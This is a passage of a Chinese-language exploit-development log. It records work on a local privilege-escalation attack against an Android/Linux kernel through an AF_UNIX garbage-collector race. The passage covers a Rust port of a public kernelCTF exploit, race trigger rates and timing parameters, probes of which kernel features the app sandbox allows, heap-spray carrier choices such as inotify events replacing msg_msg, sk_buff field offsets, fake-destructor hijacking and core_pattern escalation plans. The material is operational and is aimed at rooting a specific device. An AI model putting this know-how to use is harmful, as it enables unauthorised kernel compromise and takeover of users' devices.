  - **最小 free−dup 间隔 = 0.0 µs**（同时间戳、不同 CPU 的刀锋
    案例）。

### 70.3 解读

- victim skb 的 hitlist purge 与 V 的 `scm_fp_dup` 可以落在同一
  瞬间；谁先谁后取决于两个 CPU 上的实际指令交错。
- 无负载时两者可以重合；一旦 spray/churn 起来，purge 被推迟
  1–3 ms，窗口关闭。
- 若要在 freed fpl 上做 reclaim，需要：
  1. GC 期间保持低负载（让 purge 贴近 dup）；
  2. 在 free 的同一瞬间/之后极短窗口内，在释放 CPU 上做
     free/alloc 或预置对象；
  3. 或使用 libfault EFAULT 分段把 V 的 dup 精确停在 free
     之后。

### 70.4 当前判定

56661 的 race/fault/时序机制已经完整量化；剩余的是
“free 与 dup 的同一瞬间”上的 reclaim 工程，以及之后的
fake fpl/arm64 收尾。该工程仍需要新的实现（低负载 GC +
极短窗口 reclaim，或 EFAULT 分段），不是参数扫描。

## 71. 56661 项目阶段总结（2026-11-24）

### 71.1 已验证资产

工程：`<workspace>/ek56661/`

- `ring.rs` 的 ringcal/ringrace：
  - ring/oracle SCC-death 竞争在 g142 可复现，win 率
    0.04%–25%，最高约 109 wins/s；
  - victim fault 拷贝（1024 页 scatter，major fault 3.5–8 ms）；
  - `--fire-delay`、`--no-load`、`scmd`/skbfree kprobe 配套。
- `faultprobe`：冷页 scatter 241 µs vs 热页 3 µs（无特权）。
- skbfree kprobe：`unix_destruct_scm fpl=+0x38 first=+0xe0`，
  已量化 free CPU 与时间。
- 关键时序结论：
  - oracle win 只代表队列被摘空；victim skb 的 hitlist purge
    在 V 的 `scm_fp_dup` 之后 0–2.8 ms（no-load 最小 0.0 µs）；
  - spray/churn 负载会把 purge 推迟 1–3 ms；
  - close/res、fire-delay 都不能把 free 移到 dup 之前；
  - 单次 recvmsg 的 1024 iovec / major-fault 拷贝已到上限。

### 71.2 未完成

1. 让 free 落在 V 的 dup 之前或同一瞬间的 reclaim：
   需要 libfault 风格的 EFAULT 分段/部分重映射，或低负载
   GC + 极短窗口的释放 CPU reclaim；
2. SLUB co-location groom（无 tmpfs xattr，需 skb-head 等价物）；
3. fake fpl 内容（scm_fp_list/user_struct/pipe_buffer，由
   2048 字节 skb-head payload 承载）；
4. arm64 cred/SELinux 收尾与干净设备验证。

### 71.3 建议

- 若继续 56661：下一阶段应先实现 libfault 的 EFAULT 分段
  机制（这是公开 PoC 能把 free 放进 peek 窗口的关键），再谈
  reclaim/groom。
- 若以“尽快完成独立 LPE”为优先：转回已有 arm64 写原语/
  适配基础的 98260、64560、99491。

当前 56661 尚未形成 LPE；race/fault/仪表化资产已保留。

## 72. 56661 EFAULT 分段机制实现与 GC 窗口验证（2026-11-24）

### 72.1 实现（Rust，独立实现，未复制公开代码）

`ek56661/src/faultmap.rs`：

- **分段布局**：`(cold, warm)` 段列表 + 末尾 gate 页。每个 cold 字节是
  独立的 1 字节 iovec，指向 MAP_PRIVATE 文件页；warm 字节指向匿名
  缓冲区。
- **冷页来源**：512 KiB 步长的文件槽位（自建 scratch 文件，或
  `/system/framework/*.jar`、`/system/lib64/*.so`、`/apex/.../libart.so`
  等现有可读文件，多归档轮转）。`retarget()` 把每页移到同档案的下一个
  未触碰槽位，映射地址不变，iovec 数组无需重建。
- **前沿 oracle**：`frontier()` 只扫描 warm 检查点（快照为 0），
  不做缺页即可判断内核拷贝进度。
- **EFAULT 门**：`arm_gate()` 把 gate 页设为 PROT_NONE；`inject_next()`
  在当前前沿之后的下一个 cold 块上装门并返回逻辑终点。
- **重冷**：`recold()` = MADV_DONTNEED + 整文件/逐页
  POSIX_FADV_DONTNEED + warm 缓冲重置。`build()` 时对文件设
  POSIX_FADV_RANDOM（公开 PoC 的 prepare_fault_full 同款做法）。
- 命令：`fseg` 自检、`ringseg` 接入 ring 竞争；`skbprobe` 用于
  ftrace 时钟校准。

### 72.2 冷页窗口测量

- 128 页 @512 KiB（自建 scratch 文件，单进程 40 轮）：
  **9–15 ms/轮稳定**，约 80–125 µs/页；warm 对照 4–58 µs。
- 4 KiB / 64 KiB 步长会快速衰减：首次缺页的 readahead 会把相邻槽位
  拉进 page cache，重冷后仅剩 4–5 µs/页。**512 KiB 步长是必要的**
  （公开 PoC 的选择在本机成立）。
- 同一 inode 跨进程复用会失效（上一进程重缺页过的页，fadvise 不再
  驱逐）。新 inode/新偏移窗口内可稳定 40+ 轮。

### 72.3 安全模式：预装门（armed gate）

内核 6.12 源（stable v6.12.58/v6.12.90 与 ACK android16-6.12）确认：

- `unix_stream_read_generic()` MSG_PEEK 路径先 `recv_actor` 拷贝，
  再 `if (UNIXCB(skb).fp) unix_peek_fds()`；
- EFAULT 拷贝失败走 `break`，不调用 `unix_peek_fds`；
- 回溯 `scm_fp_dup()` 会 `get_uid(fpl->user)`，若 fpl 槽位被
  init_on_alloc 的零页回收 → `get_uid(NULL)` → oops（panic_on_oops=1）。

因此本轮采用：victim 消息固定 2048 B，map 总长 < 2048 且 gate 预装
PROT_NONE，**victim 必然在 dup 之前 EFAULT 退出**。此模式可安全测
时序/回收，不会走到 get_uid 崩溃路径。此前两次设备重启与未加门的
ringseg 运行相关，现已消除该路径。

### 72.4 device 内核的漏洞代码确认

- kallsyms：`unix_peek_fpl`、`unix_peek_fpl.unix_peek_lock`、
  `__unix_gc`、`unix_gc` 均存在（g142 合入了 8b90a9f819dc 系列）。
- ACK android16-6.12 `net/unix/garbage.c`：

```c
void unix_peek_fpl(struct scm_fp_list *fpl)
{
    if (!fpl || !fpl->count_unix) return;
    if (!READ_ONCE(gc_in_progress)) return;   /* 漏洞：false 时不发 barrier */
    spin_lock(&unix_peek_lock);
    raw_write_seqcount_barrier(&unix_peek_seq);
    spin_unlock(&unix_peek_lock);
}
```

`unix_scc_dead()` 用 `read_seqcount_begin/retry`，seqcount 变化时把 SCC
推迟到下一轮；`unix_vertex_dead()` 用
`total_ref == vertex->out_degree` 判定。修复 d82ba05263c6 把
`gc_in_progress = true` 移入 GC work 函数，使得“GC 正在跑”时该标志
始终为真。**利用条件**：一个 GC work 在 `gc_in_progress == false` 时
运行，且其 `unix_scc_dead()` 检查与 victim 的数据拷贝重叠——此时
peek 不发 barrier，GC 不推迟，S/fpl 在 dup 之前被 purge。

### 72.5 ftrace 实测（armed gate，skbfree first=0x42）

- double_schedule 拓扑（3101 次尝试）：8 次 oracle win ↔ 8 次 S 释放；
  stacktrace 运行 6/6 的释放栈为 `unix_destruct_scm ← __unix_gc ←
  kworker`（确为 GC purge）。
- 与 victim `[t0,t1]` 对齐：**6/6 次 GC 释放在 t1 之后 240–600 µs**
  （尝试间隙），不在拷贝窗口内。
- 时钟校准（skbprobe）：trace mono 与 mono_ns 偏差仅 +1–6 µs，
  因此这不是时钟误差。
- 单次 direct GC（close 一个 AF_UNIX socket）不产生收集；
  20 µs 间隔的 GC 风暴在 2856 次尝试中 0 次 S 释放。

### 72.6 结论与下一步

- EFAULT 分段/前沿/门/多档案冷页已在 Rust 中完整实现并验证，
  victim 可在 dup 前被稳定停在多毫秒窗口内，且安全模式不会触发
  get_uid 崩溃。
- 仍未实现“free 落在拷贝窗口”：现有拓扑/触发方式下，GC 要么在
  拷贝结束后才收集 S，要么因 peek 的 seqcount 被推迟。
- 下一阶段（按优先级）：
  1) 在 `__unix_gc` 入口/`gc_in_progress` 写入处加 kprobe，识别
     `gc_in_progress == false` 的 desync 运行，并与拷贝窗口对齐；
  2) 用“先触发 A work，拷贝中再触发 B work”的双触发时序，制造
     运行中 B 的 flag=false；
  3) 一旦 kprobe 看到 free ∈ [t0,t1]，再开 marker spray（本轮
     `c47` 扫描在窗口内无命中），随后解决受控 kmalloc-4k 内容
     （tmpfs xattr 不可用）与 arm64 收尾。

### 72.7 desync 观测与 close-adup 实验（同日续）

- kprobe `p:gcentry __unix_gc flag=@gc_in_progress:u8`（设备 kallsyms
  有 `gc_in_progress`）：
  - 3 s / 3547 次尝试：5726 次 GC work，其中 **2065 次入口
    flag=0（desync）**；
  - **71 次 desync GC 运行与 victim 拷贝窗口重叠**（最长 727 µs），
    但期间没有任何 S 释放。
- 关键实验：direct 模式 + GC 风暴（每 20–100 µs close 一个 socket）+
  **拷贝中由主线程 close(a_dup)**（去掉用户态对 A 的文件引用，syscall
  自身的引用仍在）：
  - 每尝试几乎必产生一次 S 释放（1039 次尝试 / 1041 次释放），
    说明 refcount 检查确实是此前的阻塞点；
  - 释放相对 victim 返回 t1 的滞后：p50 ≈ 0.51 ms，p90 ≈ 0.75 ms；
    长窗口运行（128 页，前 10 次 vdur 9.5–12 ms）同样 **0 次落在
    窗口内**，全部在 t1 之后约 0.5 ms。
- 解释：释放需要 A 的 file_count 降到 inflight 数；拷贝期间除了
  syscall 的 `sockfd_lookup` 引用（多线程进程 `fdget` 会实打实
  `get_file`）之外没有别的引用，因此收集只能发生在 recvmsg 返回、
  syscall 释放文件引用之后。`unix_peek_fpl` 的 seqcount 只保护
  “检查 vs peek_fds” 的窗口，不能绕过 refcount。
- 由此得到的可检验结论：要“free 落在拷贝窗口”，victim 的 recvmsg
  必须在不持有 socket 文件引用的进程里执行——即 **单线程进程
  （fork 子进程）**：单线程时 `fdget` 走 light path 不增加
  file_count，而 `close(a_dup)` 后进程对 A 无任何用户态引用，
  `unix_vertex_dead` 才可能在拷贝中途成立。
- 下一步（按顺序）：
  1) `--victim-fork`：fork 一个单线程 child 做 recvmsg（MAP_PRIVATE
     冷页映射随 fork 继承；child 自己 recold/装门，父进程负责
     ring 构建、GC 风暴与计时，结果经共享内存/管道回传）；
  2) 验证单线程 child 下 free 是否落进 [t0,t1]；若是，接 marker
     spray 与受控 kmalloc-4k 回收；
  3) 若 fork 方案仍失败，重新审视公开 PoC 多线程 victim 的
     file_count 路径（其 adup 的引用记账与本实现的差异）。

### 72.8 unix_add_edges 语义（ACK android16-6.12）

`scm_stat_add()` → `unix_add_edges(fp, u)`，其中 `u` 是 sendmsg 的
发送 socket；对 fpl 中每个 fd：

```c
edge->predecessor = inflight;   /* fd 指向的 socket（referent） */
edge->successor   = receiver;   /* 发送方 */
unix_add_edge(): vertex = predecessor->vertex; vertex->out_degree++;
```

- `vertex->out_degree` = 指向该 socket 的 inflight 引用数；
- `unix_vertex_dead()`：`total_ref = file_count(predecessor 的 socket
  file)`，要求 **total_ref == out_degree**，即该 socket 没有任何
  userspace fd / syscall 引用；
- `unix_collect_skb()` 对每个 vertex 取 `edge->predecessor` 的
  receive queue（即该 socket 自己收到的 skb）splice 到 hitlist。

落实到 victim：S 在 a_infl 的接收队列；a_infl 的 out_degree = 2
（它的 fd 被发到 c[k] 和 B 各一次）。victim 持有 a_dup 时
file_count ≥ 3（2 inflight + a_dup，多线程下再加 fdget 的 1），
不可能等于 2；close(a_dup) 且 syscall 退出后才等于 2。这与
72.7 的实测完全一致，也意味着**在 victim 的 recvmsg 进行期间，
它自己 peeks 的 socket 永远不满足 dead 条件**——公开 PoC 声称的
“peek 中途释放 S”必然依赖某个我们尚未复现的细节，或其 UAF 的
skb/队列并非 victim 所持有 socket 的接收队列。
- 下一步：在设备上直接 instrument `unix_vertex_dead()`
  （入口 vertex 指针、返回值，以及 BTF 偏移下的 out_degree/
  file_count），看一次尝试里到底哪个 vertex/SCC 被判定为 dead、
  何时收集，和 victim 的 [t0,t1] 对齐。这是消除上述矛盾的最短路径。

## 73. 官方 exp533 源码到手：56661 竞争在 g142 复现（2026-11-24）

### 73.1 材料来源

- jsdelivr 因仓库 >50 MB 拒绝大文件，改用
  `git clone --depth 1 --filter=blob:none --sparse
  https://github.com/google/security-research` + sparse-checkout，
  取得 `pocs/linux/kernelctf/EK-56661_lts/`：
  - `docs/exploit.md`（官方机制说明）
  - `original.tar.gz` → `exploit.cc`（583 行，完整官方利用）
  - metadata：exp533，lts-6.12.93，~99% 稳定，无需单独 KASLR 泄漏。

### 73.2 官方竞争结构与此前实现的根本区别

官方不是“peek victim 的同时 GC 释放 victim 队列”（我们 §72 的
ring/oracle 是错的拓扑），而是利用 GC 的顶点检查顺序：

1. 建长环：STREAM victim_pair；1900 个 DGRAM socketpair 链；
   `victim -> chain[0] -> ... -> chain[N-1](receiver) -> victim`；
   只保留 receiver 的 userspace fd，其余 socket 全部关闭，仅剩
   inflight 引用。Tarjan DFS 从 victim 开始、receiver 最后。
2. 两个 GC work 的 desync：gc_thread 触发第一个 GC，等 kworker
   进入 `__unix_gc`（15 µs）；recv_thread 再触发第二个 GC；等第一个
   释放 `unix_gc_lock`（send_fd 同步）后，第二个 work 以
   `gc_in_progress == false` 运行。
3. 关键时序（gc_delay）：第二个 work 已检查 victim 顶点（判 dead）、
   尚未检查 receiver 时：
   - `recv_fd(receiver, MSG_PEEK)` → `get_file(victim)`，victim
     f_count +1（此时 victim 早已被检查，不需要 dead）；
   - `close(receiver)` → receiver f_count -1，使随后 receiver 的
     dead 检查成立；
   - 第二个 work 继续走到 receiver（dead）→ **purge victim 的接收
     队列**，而 userspace 仍持有 victim 的 fd。
4. 由于 desync 使 `unix_peek_fpl` 跳过 seqcount barrier，这次
   MSG_PEEK 不会让 GC 丢弃检查结果。

这解释了 §72 的“refcount 墙”：victim 在检查时没有任何 userspace
引用，引用是在检查之后经 receiver 的 MSG_PEEK 才出现的。

### 73.3 g142 复现（Rust 独立实现）

新增 `src/official.rs`（`offrace`）：1900 链 DGRAM、STREAM victim、
双线程 barrier + 15 µs kworker 等待 + `unix_gc_lock` 同步 +
gc_delay + receiver peek/close + victim 队列 purge 检测。

实测（App 域，每档 10 次）：

```
delay_ns=5000  triggered=1/10
delay_ns=10000 triggered=0/10
delay_ns=15000 triggered=3/10
delay_ns=20000 triggered=0/10
delay_ns=30000 triggered=2/10
delay_ns=40000 triggered=0/10
```

**漏洞在 g142 上复现**：victim 的接收队列在 userspace 持有其 fd 的
情况下被 GC purge。6000 次串行尝试未崩溃。

### 73.4 下一步（官方 Step 2.3）

1. victim 队列首个 skb 改为目标消息：数据 + 251 个 pipe fd
   （官方用 251 而不是 253，避开 kmalloc-4k freelist 指针 @2048）。
   发送顺序要在环边消息之前，使 `skb_peek` 命中目标 skb。
2. 在 purge 前后以 `scm_fp_dup_delay` 对 victim 做 MSG_PEEK：
   `scm_fp_dup` 的 kmemdup 先取走 count/fp 数组，随后 251 次
   `get_file` 被 timerfd 风暴拉长；kworker 在循环中途释放 fpl。
3. 同一时刻由 gc_thread 发送 fd 触发新的 `scm_fp_list` 分配，
   回收被释放的 fpl 槽位，使部分 pipe 的 `get_file` 落在别的
   file 上（f_count 少计）。
4. 之后按官方流程：pipe_inode_info 占位 → pipe_buffers Order-2 →
   skb fragment 回收 → `core_pattern`；arm64 收尾另行适配。

我方 faultmap 的慢拷贝不再是核心（官方用 timerfd 风暴拉伸
get_file 循环），但仍可用于 purge 时刻的观测与前沿校验。

### 73.5 官方环移植的调参与 Step 2.3 原型（同日续）

- `offrace` 延迟扫描（每次 4 次尝试，kw_delay=3 µs）：
  10000→1/4、18000→2/4、40000→1/4，其余 0/4；总计 4/56 ≈ 7%/次。
  触发点分散且跨会话不稳定，与官方“大量尝试 + 延迟抖动”的设计一致
  （官方 MAX_RACE_ATTEMPTS=10000，DELAY 5000..20000 步进 5000）。
- `offrace2`（victim 队列首个 skb = 2048 B 0x42 + 251 pipe fd；
  close(receiver) 后立即对 victim 做 MSG_PEEK）：
  - 在 10k/18k/40k 及更早的 15k/30k 共约 50+ 次尝试中 **purged=0**，
    但每次 peek 都能取回 251 个 fd；
  - 解释：victim 的 dead 检查发生在 DFS 完成后的 unix_scc_dead
    逆向遍历里（victim 先、receiver 后）。只要 victim 检查早于
    gc_delay，之后 peek 的 fdget 引用不影响结果；若检查晚于
    gc_delay，则 receiver peek 的 get_file(victim) 与 victim peek 的
    fdget 都会让检查失败。当前成功率低，需要更多抖动尝试与
    kprobe 对齐验证，而不是结构问题。
- 下一步：
  1) 给 offrace/offrace2 加每尝试随机延迟抖动，跑到每次运行 ≥50%
     触发（约需 10–20 次成功窗口）；
  2) 用 `gcentry flag=0` + `skbfree first=0x42` 在同一 offrace2 运行里
     验证：desync GC 运行、victim skb 释放、以及 scm_fp_dup 是否
     落在释放前后；
  3) 命中后接 timerfd 风暴拉长 251 次 get_file，并让 gc_thread 以
     发送 fd 的方式回收 fpl 槽位（官方 Step 2.3 收尾）。

### 73.6 抖动尝试与 kprobe 对齐（同日续）

- 抖动模式（gc 4–40 µs / kw 2–10 µs 随机）：
  - `offrace`：9/150 ≈ 6% 触发；
  - `offrace2`（251 pipe + victim peek）：1/150 触发，但 150/150 都
    取回 251 个 fd。
- kprobe 对齐（offrace2，200 次，mono 时钟）：
  - `scm_fp_dup` 600 次、`gcentry flag=0` 10363 次、`skbfree
    first=0x42` **199 次且全部在 kworker**；
  - **0 次 free 落在同一 fpl 的 scm_fp_dup 区间内**，50 µs 内的
    “紧随”也为 0；这 199 次释放是每次尝试收尾（下一次 attempt 的
    GC）收集上一轮环造成的，不是竞争窗口内的 purge。
- 结论：offrace2 目前把“receiver peek+close”和“victim peek”压在一起
  （close 后立即 peek）。官方是**两个独立时间点**：gc_delay 处做
  receiver peek/close，peek_time 处才做 victim MSG_PEEK，使
  scm_fp_dup 恰好落在 kworker 的 unix_destruct_scm 上。
- 下一步：
  1) 在 `official.rs` 增加独立 `--peek-time`（相对同步点的绝对延迟），
     把 victim peek 与 receiver close 解耦；
  2) 细扫 gc_delay（触发窗口）+ peek_time（dup 对齐），并加
     timerfd 风暴扩宽 recv 线程的窗口；
  3) 用 `skbfree fpl == scmdup fpl 且 free ∈ dup 区间` 作为命中判据。

### 73.7 race2 命中与 kprobe 解析修正（同日续）

- race2（官方双触发 + timerfd 风暴 + fault map，参数按本机标定：
  gc 4–40 µs、dup 0–4 µs、peek 0–20 µs、kworker 4 µs、200 timers）：
  - **attempt=25 出现 STAGE2 RACE HIT**：
    `gc_delay=8000 dup_delay=0 peek_count=251 purged=1`
    （victim 队列在 userspace 持有 fd 时被 purge，且 peek 拿回了
    251 个 pipe fd）；
  - diag=0xf，之后的 KRW step 失败（符合“fpl 未在 dup 期间释放”）。
- **重要修正**：此前“free 不在 dup 区间”的结论源于解析 bug——
  `scmdup` 的 `%x0` 打印十六进制（0xffffff…），而 `skbfree` 的
  `+0x38(%x0):u64` 打印十进制；旧 parser 的 `fpl=(\d+)` 把
  `0xffffff…` 截成 `0`，导致永远匹配不上。已改为按前缀解析。
- 用修正后的 parser 重析 race2 trace（25 次尝试、74 个 dup、25 个
  free）：**free-inside-dup 仍为 0**，且 free 与 dup 的 fpl 不相同、
  时间相差 ms 级——即命中时的释放发生在 dup 之后较久（更像收尾
  GC），不是官方 Step 2.3 需要的“dup 循环中途释放”。
- 下一步：围绕命中点（gc≈8 µs、peek≈15 µs）做 dup_delay 0–5 µs
  细扫（step 0.1–0.2 µs）+ 增加 timer 数（200→700），以修正后的
  parser 判定 `free ∈ dup 区间`；命中后即可接官方 fpl 回收与
  pipe/core_pattern 链路。

### 73.8 dup_delay 细扫与 scm_fp_dup 区间测量（同日续）

- 参数：gc=8 µs、peek=15 µs、dup 0–5 µs step 0.1 µs、700 timers、
  `--no-hold`（命中不再挂起子进程，扫描可继续）。
- 结果（140 次）：reports=140、purged=1、peek251=140。
- kprobe（修正 parser）：419 个 scm_fp_dup 区间、139 个
  skbfree(first=0x42)；**free-inside-dup 仍为 0**，500 µs 内紧随
  也是 0。free 的 fpl 地址虽然都曾被 dup（跨子进程地址复用），
  但同一子进程内没有落在 dup 区间。
- 区间长度分布：p50=8 µs、p90=21 µs、p99=124 µs、max=351 µs —
  仅靠 timerfd 风暴不足以把 251 次 `get_file` 拉长到 ms 级。
- 下一步：启用 stage2 已有但本轮关闭的 **refcount 争用 hammer**
  （在其它 CPU 上反复 dup/close 这 251 个 pipe write-end），
  把 get_file 循环拉长（此前实测可到 ~1 ms），再做
  gc/peek/dup 三维细扫，以 `free ∈ dup 区间（同子进程 fpl）`
  为命中判据。

### 73.9 hammer 结果与官方 exploit.cc 的替代路径（同日续）

- 开启 4 个 refcount 争用 hammer（dup/close 251 个 pipe write-end）后：
  - purged=0/140；dup 区间 p50=7 µs、p90=19 µs、p99=28 µs、
    max=120 µs——**hammer 没有拉长 get_file 循环**，反而更短；
  - free-inside-dup 仍为 0。
- 结论：pipe/scm_fp_dup 变体（docs/exploit.md 描述的 251 pipe 路线）
  的时序窗口仍未打开；GC purge 发生率本身也只有 ~1%，两者叠加
  难度很高。
- **重要战略发现**：我们 sparse-clone 拿到的官方 `exploit.cc`
  （original.tar.gz，583 行）**不是** pipe/scm_fp_dup 变体，而是
  OOB skb destructor + msg_msg 跨缓存变体：
  1. vuln_prepare：victim 队列里放一个 MSG_OOB skb，前后各夹
     NUM_SANDWICH_SKBS 个普通 skb；
  2. 同一个双 GC desync 竞争 purge victim 队列（我们已在本机复现，
     offrace ~6%）；
  3. release_skb_cache 释放夹层 skb，使 OOB skb 所在页回到 PCP；
  4. 跨缓存 msg_msg 喷射伪造 sk_buff（destructor_arg/head/users 等
     字段），
  5. `recv(victim, MSG_OOB)` → consume_skb(skb.prev) → 调用伪造
     destructor → core_pattern 提权。
- 该路径**不需要 scm_fp_dup 的 get_file 欠计**，只需要 purge 竞争
  （已具备），因此比 pipe 变体更适合作为下一步：移植其
  Step 3–5（msg_msg 喷射 + OOB 读取），符号/偏移按 g142 vmlinux
  重新计算。
- 备选：继续 pipe 变体，但需要真正的 dup 拉长手段（例如在
  get_file 目标 file 上制造跨 CPU 的引用计数争用或换用更大的
  fd 数），短期性价比低。

### 73.10 OOB 变体复现（exploit.cc Step 1–2）

- `offrace --oob` 现在按官方 `vuln_prepare()`：
  - 独立 sandwich socketpair 先发 16 个单字节 skb；
  - 在 victim peer 上 `send(..., MSG_OOB)` 1 字节；
  - 再发 16 个单字节 skb；
  - 然后建 1900 环并只保留 receiver。
- 双 GC desync 竞争不变。实测抖动 120 次：**triggered=6/120 ≈ 5%**
  （与无 OOB 版本同量级）。
- 结论：官方 exploit.cc 所需的第一阶段（OOB skb 在 victim 队列中被
  purge）在 g142 可复现。

### 73.11 移植 Step 3–5 的清单（下一阶段）

1. SysV msg_msg FFI：`msgget/msgsnd/msgctl`；按官方 64 队列 × 78 条
   0x100 字节消息做跨缓存喷射，伪造 sk_buff（destructor_arg/head/
   users 等字段）。
2. g142 arm64 的 sk_buff 字段偏移（BTF）与可用的 destructor 调用
   gadget；官方是 x86_64 的
   `movq %rdi,(%rdi); movq 0x38(%rdi),%rdi; lock decl 0x100(%rdi)`，
   arm64 需另找等价 gadget（或改用伪造函数指针的直接调用路径）。
3. core_pattern 的 mode 字段地址（g142 vmlinux 符号）与 KASLR 基址
   泄漏（官方 `leak_kaslr_base` 用 page-count 侧信道，需适配 arm64）。
4. 命中判据：purge 触发 + release_skb_cache 后 OOB 页被 msg_msg
   回收 + `recv(MSG_OOB)` 不崩溃且 core_pattern.mode 递减。

## 74. 56661 两个官方变体在 g142 的阻塞点与路线评估（2026-11-24）

### 74.1 决定性配置事实

- App 域与 root 下 `msgget()` 均返回 ENOSYS；`zcat /proc/config.gz`：
  - `# CONFIG_SYSVIPC is not set`
  - `# CONFIG_POSIX_MQUEUE is not set`
- 结论：**官方 exploit.cc（OOB skb destructor + msg_msg 跨缓存）在
  g142 不可移植**——msg_msg 载体在内核配置里不存在。
- 另一官方变体（docs/exploit.md 的 251 pipe + scm_fp_dup 欠计）在
  g142 也被阻塞：其伪造 fpl 需要 tmpfs simple_xattr，而
  `CONFIG_TMPFS_XATTR=n`。

### 74.2 当前 56661 资产（已复现/已验证）

- 官方双 GC desync 竞争（1900 环、STREAM victim、receiver peek/close）
  移植为 `official.rs::offrace`：抖动扫描 ~5–6% 触发
  （e.g. 9/150、6/120 OOB 变体）；
- OOB sandwich 变体（exploit.cc Step 1）在本机同样 ~5% 触发；
- kprobe 套件（scmdup/skbfree/gcentry flag、mono 时钟）+ 修正后的
  fpl 解析；race2 双触发 + timerfd 风暴 + fault map 全链路；
- 官方源码与文档已存档（sparse clone）。

### 74.3 剩余可选路线（56661 自研）

1. 寻找替代的“持久、用户可控内容”的 kmalloc 载体：
   - `add_key`/user key payload（CONFIG_KEYS 需确认；data 偏移 ~0x18）；
   - AF_NETLINK 用户态 skb data（nlmsghdr 头 16 B，之后用户可控）；
   - f2fs 上的 setxattr（若内核支持且 SELinux 放行，但多为瞬时分配）；
2. arm64 的 destructor/函数指针 gadget（官方为 x86_64 递减 gadget）；
3. core_pattern 地址 + KASLR 基址泄漏（官方 page-count 侧信道需适配 arm64）。

### 74.4 评估

- 56661 的“竞争触发”已打通，剩下的全部是各平台定制层
  （载体、gadget、泄漏）。这两类官方路线分别被
  `CONFIG_SYSVIPC=n` 与 `CONFIG_TMPFS_XATTR=n` 卡住，属于本机
  内核配置的硬约束，不是调参能解决。
- 若以“尽快完成独立 CVE LPE”为优先，建议把 56661 的竞争资产
  封存，转回已有 arm64 写原语/适配基础的 98260、64560、99491；
  若继续 56661，则下一步必须先验证一个可用的受控 kmalloc 载体
  （先确认 CONFIG_KEYS 与 netlink 路径的可行性）再谈 gadget。

### 74.5 受控 kmalloc 载体的逐项排除（g142，非特权域）

| 载体 | 结果 |
|---|---|
| msg_msg（SysV IPC） | `CONFIG_SYSVIPC=n`、`CONFIG_POSIX_MQUEUE=n`，app/root 均 ENOSYS |
| simple_xattr（tmpfs） | `CONFIG_TMPFS_XATTR=n` |
| user key payload | app: seccomp ENOSYS；shell(uid 2000): SELinux EACCES；仅 root 成功 |
| AF_NETLINK skb data | app: 所有协议 `socket()` EACCES（SELinux） |
| f2fs xattr | `CONFIG_F2FS_FS_XATTR=y`，但 setxattr 是瞬时分配，非持久喷射 |
| UNIX skb head | 可用，但数据在 +0x40、头部前 0x40 被 init_on_alloc 清零，无法控制偏移 0 处的字段 |
| fault 同步 | `CONFIG_USERFAULTFD=y`（额外发现），但载体仍是瓶颈 |

结论：g142 的非特权域**没有可用的“持久、用户可控内容”kmalloc
载体**。这正是两个官方变体（tmpfs xattr / msg_msg）与最直接的
替代品全部失效的原因，属于本机加固配置的结构性约束。

### 74.6 载体调研结论：inotify 事件是可行的 msg_msg 替代品

**非特权域可用性（g142，App 域实测）**

| 机制 | 结果 |
|---|---|
| io_uring_setup | ENOSYS（seccomp） |
| userfaultfd | ENOSYS（seccomp，尽管 CONFIG_USERFAULTFD=y） |
| perf_event_open | EACCES（SELinux） |
| io_setup | EFAULT（参数问题，待复核；非决定性） |
| inotify_init1 | 可用（fd 成功） |
| epoll_create1 | 可用 |
| SO_ATTACH_FILTER（经典 BPF） | 可用（返回 0） |

**inotify 事件对象**

ACK 源码 `fs/notify/inotify/inotify.h`：

```c
struct inotify_event_info {
	struct fsnotify_event fse;   /* struct list_head list; 0x00 */
	u32 mask;                    /* 0x10 */
	int wd;                      /* 0x14 */
	u32 sync_cookie;             /* 0x18 */
	int name_len;                /* 0x1c */
	char name[];                 /* 0x20，用户可控（任意非 NUL、非 '/' 字节） */
};
```

- 分配大小 = 0x20 + name_len + 1，可通过 name 长度精确落到
  kmalloc-256（如 name_len≈0xDF）；
- 0x00/0x08 是事件链表的真实内核指针（与 msg_msg 的 m_list 同构）；
- 0x20 起用户可控，覆盖官方 fake sk_buff 所需字段范围
  （0x38/0x60/0xc0/0xd4 都在 name[] 内，前提是 g142 偏移相近）；
- 事件在读取前持久排队（fs.inotify.max_queued_events），可大批量喷射。

**OOB 路径对 fake sk_buff 的具体要求**（ACK g142 源码）

`unix_stream_recv_urg()`：

```c
oob_skb = u->oob_skb;                    /* 指向已释放、被回收的内存 */
if (!(flags & MSG_PEEK)) {
	WRITE_ONCE(u->oob_skb, NULL);
	if (oob_skb->prev != &sk->sk_receive_queue &&
	    !unix_skb_len(oob_skb->prev)) {
		read_skb = oob_skb->prev;        /* 读 fake prev */
		__skb_unlink(read_skb, ...);     /* 链表写 */
	}
}
...
consume_skb(read_skb);                   /* 调 fake destructor */
```

即 fake 对象需要：prev 指向另一个 fake skb 且其 len 字段为 0；
随后 `__skb_unlink` 与 `consume_skb → destructor` 依次被调用。
inotify 事件的链表指针天然指向其它同布局事件（name[] 可控），
结构上可以满足；具体字段偏移需用 g142 BTF 的 sk_buff 布局核对。

**结论**：56661 在 g142 并非完全无解——inotify 事件可替代 msg_msg
作为跨缓存载体；剩余工作是 (a) g142 sk_buff 字段偏移与 arm64
destructor/gadget、(b) KASLR 泄漏。是否继续投入由下一步决定。

### 74.7 g142 sk_buff BTF 与 inotify 载体兼容性（2026-11-24）

设备 BTF（`bpftool btf dump file /sys/kernel/btf/vmlinux`，root）：
`struct sk_buff` size=248（0xf8），关键字段：

| 字段 | 偏移 |
|---|---|
| next / prev（list） | 0x00 / 0x08 |
| destructor（union with _skb_refdst） | 0x60 |
| len | 0x70 |
| consumed（UNIXCB，cb@0x28 + 0x18） | 0x40 |
| head | 0xd8 |
| data | 0xe0 |
| users | 0xec |

`struct inotify_event_info`：name[] @0x20（可控，任意非 NUL、非 '/' 字节），
size=32；分配 = 0x20 + name_len + 1，可精确落在 kmalloc-256。

**OOB 路径要求 vs inotify 可控区**

`unix_stream_recv_urg()` 需要：
1. `oob_skb->prev != &sk_receive_queue`：prev@0x8 是事件链表指针，
   恒指向其它事件/链表头，满足；
2. `unix_skb_len(oob_skb->prev) == 0`（len==consumed）：
   prev 指向另一个同布局事件，其 len@0x70 与 consumed@0x40 都落在
   name[] 内（name[0x50] 与 name[0x20]），可用非零字节令二者相等
   （文件名字节不能为 NUL 或 '/'，但等式可以用非零值满足）；
3. `read_skb = oob_skb->prev` 后 `__skb_unlink(read_skb)`：
   用该事件的链表指针做两次链表写；
4. `consume_skb(read_skb)` → `skb->destructor` @0x60 = name[0x40]，
   完全可控。

